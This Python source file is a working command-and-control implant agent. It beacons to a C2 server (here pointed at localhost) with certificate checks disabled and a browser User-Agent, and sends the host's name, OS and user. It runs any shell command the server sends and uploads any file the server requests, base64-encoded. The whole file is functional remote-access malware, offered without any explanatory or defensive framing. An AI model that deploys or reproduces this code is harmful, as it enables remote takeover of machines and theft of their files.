import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
import requests, platform, getpass, uuid, time, random, subprocess, os, base64

C2_URL          = "https://127.0.0.1:5443"
BEACON_INTERVAL = 5
JITTER          = 0
AGENT_ID        = str(uuid.uuid4())

def get_sysinfo():
    return {
        "id":       AGENT_ID,
        "hostname": platform.node(),
        "os":       platform.system() + " " + platform.release(),
        "username": getpass.getuser(),
    }

def execute_command(command: str) -> str:
    try:
        result = subprocess.run(
            command, shell=True,
            capture_output=True, text=True, timeout=30
        )
        out = result.stdout + result.stderr
        return out.strip() if out.strip() else "(no output)"
    except subprocess.TimeoutExpired:
        return "[!] Command timed out"
    except Exception as e:
        return f"[!] Error: {str(e)}"

def handle_file_request(file_req_id: int, path: str) -> dict:
    """Read file from disk and return base64 encoded content"""
    try:
        with open(path, "rb") as f:
            content = base64.b64encode(f.read()).decode()
        return {"file_req_id": file_req_id, "file_content": content}
    except Exception as e:
        return {"file_req_id": file_req_id, "file_content":
                base64.b64encode(f"[!] Error reading file: {e}".encode()).decode()}

def beacon(task_id=None, result=None, file_data: dict = None):
    payload = get_sysinfo()
    if task_id is not None and result is not None:
        payload["task_id"] = task_id
        payload["result"]  = result
    if file_data:
        payload.update(file_data)
    try:
        resp = requests.post(
            f"{C2_URL}/beacon",
            json=payload, timeout=10, verify=False,
            headers={"User-Agent": "Mozilla/5.0"}
        )
        return resp.json()
    except Exception as e:
        print(f"[!] Beacon failed: {e}")
        return {"command": "sleep"}

def main():
    print(f"[*] Agent {AGENT_ID} started — beaconing every {BEACON_INTERVAL}s")
    pending_task_id = None
    pending_result  = None
    pending_file    = None

    while True:
        response = beacon(
            task_id   = pending_task_id,
            result    = pending_result,
            file_data = pending_file
        )
        pending_task_id = None
        pending_result  = None
        pending_file    = None

        command = response.get("command", "sleep")
        task_id = response.get("task_id")

        if command == "exit":
            print("[*] Exit received")
            break

        elif command == "file_request":
            file_req_id = response.get("file_req_id")
            path        = response.get("path")
            print(f"[*] File request: {path}")
            pending_file = handle_file_request(file_req_id, path)

        elif command != "sleep":
            print(f"[*] Task {task_id}: {command}")
            pending_task_id = task_id
            pending_result  = execute_command(command)

        time.sleep(max(2, BEACON_INTERVAL + random.randint(-JITTER, JITTER)))

if __name__ == "__main__":
    main()
